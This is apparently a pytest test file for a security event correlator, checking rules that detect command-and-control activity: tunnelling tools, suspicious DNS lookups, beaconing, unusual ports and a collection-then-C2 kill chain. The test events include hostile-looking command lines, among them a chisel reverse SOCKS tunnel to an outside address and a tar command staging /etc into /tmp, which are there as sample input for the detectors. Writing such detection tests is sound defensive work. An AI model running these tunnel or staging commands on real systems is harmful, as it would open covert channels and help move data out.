import os
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

import pytest
import pytest_asyncio
import redis.asyncio as redis

from app.engine.correlator import Correlator, TRACKED_KILL_CHAIN_TACTICS, load_rules
from app.engine.registry import RuleRegistry
from app.normalizer.decoders import decode_event

RULES_DIR = Path("/app/rules") if Path("/app/rules").is_dir() else Path(__file__).resolve().parents[2] / "rules"


@pytest_asyncio.fixture
async def redis_store():
    configured = os.getenv("TEST_REDIS_URL", os.getenv("REDIS_URL", "redis://localhost:6379/0"))
    parts = urlsplit(configured)
    client = redis.from_url(urlunsplit((parts.scheme, parts.netloc, "/12", parts.query, parts.fragment)), decode_responses=True)
    await client.flushdb()
    yield client
    await client.flushdb()
    await client.aclose()


def event(category="process", **fields):
    fields["event.category"] = category
    fields.setdefault("timestamp", datetime.now(timezone.utc).isoformat())
    return decode_event(fields)


@pytest.mark.asyncio
async def test_command_and_control_rules_validate_and_hot_reload():
    registry = RuleRegistry(RULES_DIR)
    await registry.load_initial()
    rules = {rule.rule_id: rule for rule in registry.snapshot}
    assert {"8401", "8402", "8403", "8404"} <= rules.keys()
    assert all(rules[rule_id].mitre_tactic_id == "TA0011" for rule_id in ("8401", "8402", "8403", "8404"))
    assert TRACKED_KILL_CHAIN_TACTICS.index("command_and_control") == TRACKED_KILL_CHAIN_TACTICS.index("collection") + 1
    result = await registry.reload()
    assert not result["rejected"]
    assert registry.last_error is None


@pytest.mark.asyncio
async def test_tunnel_process_dns_and_nonstandard_port_detections(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    process_cases = [
        event(process={"name": "chisel", "command_line": "chisel client 198.51.100.88:8000 R:socks"}),
        event(process={"name": "cloudflared", "command_line": "cloudflared tunnel --url http://localhost:8080"}),
    ]
    for item in process_cases:
        alert = next((alert for alert in await engine.evaluate(item) if alert.rule_id == "8401"), None)
        assert alert is not None and alert.severity == 11

    dns_cases = [
        event("dns", **{"dns.query_name": "abc123.trycloudflare.com", "dns.query_type": "A"}),
        event("dns", **{"dns.query_name": "payload.oastify.com", "dns.query_type": "A"}),
    ]
    for item in dns_cases:
        alert = next((alert for alert in await engine.evaluate(item) if alert.rule_id == "8402"), None)
        assert alert is not None and alert.severity == 11
    encoded = []
    for index in range(25):
        item = event("dns", **{"host.name": "dns-endpoint", "dns.query_name": ("A" * 48) + f"{index:02d}.example.test", "dns.query_type": "TXT"})
        encoded.extend(await engine.evaluate(item))
    assert any(alert.rule_id == "8504" for alert in encoded)

    network_cases = [
        event("network", **{"source.ip": "10.0.0.10", "destination.ip": "198.51.100.88", "destination.port": 4444}),
        event("network", **{"source.ip": "10.0.0.10", "destination.ip": "10.10.10.5", "destination.port": 31337}),
    ]
    for item in network_cases:
        alert = next((alert for alert in await engine.evaluate(item) if alert.rule_id == "8403"), None)
        assert alert is not None and alert.severity == 7

    local = event("network", **{"source.ip": "10.0.0.10", "destination.ip": "127.0.0.1", "destination.port": 4444})
    assert not any(alert.rule_id == "8403" for alert in await engine.evaluate(local))


@pytest.mark.asyncio
async def test_http_beacon_threshold_and_static_asset_exclusion(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    alerts = []
    for index in range(15):
        item = event("web", **{"source.ip": "198.51.100.42", "http.path": "/api/v2/checkin", "http.method": "GET", "host.name": "endpoint-1", "event_id": f"beacon-{index}"})
        alerts.extend(await engine.evaluate(item))
    beacon = next((alert for alert in alerts if alert.rule_id == "8404"), None)
    assert beacon is not None and beacon.severity == 11
    assert len(beacon.matched_events) == 15

    for index in range(15):
        item = event("web", **{"source.ip": "198.51.100.43", "http.path": f"/assets/app-{index}.js", "event_id": f"asset-{index}"})
        assert not any(alert.rule_id == "8404" for alert in await engine.evaluate(item))


@pytest.mark.asyncio
async def test_dns_and_sysmon_network_normalization():
    dns = decode_event("client 192.0.2.10#53000: query[TXT] abc123.trycloudflare.com IN")
    assert dns.event_category == "dns"
    assert dns.dns.query_name == "abc123.trycloudflare.com"
    assert dns.dns.query_type == "TXT"

    sysmon = decode_event({"EventID": "3", "host": {"os": "windows", "name": "ws-1"}, "SourceIp": "10.0.0.10", "DestinationIp": "198.51.100.88", "DestinationPort": "4444", "Protocol": "tcp"})
    assert sysmon.event_category == "network" and sysmon.event_code == "3"
    assert sysmon.destination.ip == "198.51.100.88" and sysmon.destination.port == 4444
    assert sysmon.network.protocol == "tcp"


@pytest.mark.asyncio
async def test_collection_then_command_and_control_triggers_kill_chain(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    collection = event(host={"name": "c2-pivot"}, process={"name": "tar", "command_line": "tar -czf /tmp/staged.tar.gz /etc"})
    c2 = event(host={"name": "c2-pivot"}, process={"name": "cloudflared", "command_line": "cloudflared tunnel --url http://localhost:8080"})
    assert any(alert.rule_id == "8301" for alert in await engine.evaluate(collection))
    alerts = await engine.evaluate(c2)
    assert any(alert.rule_id == "8401" for alert in alerts)
    chain = next(alert for alert in alerts if alert.rule_id == "9001")
    assert chain.severity == 15
    assert {"8301", "8401"} <= set(chain.correlated_rule_ids)
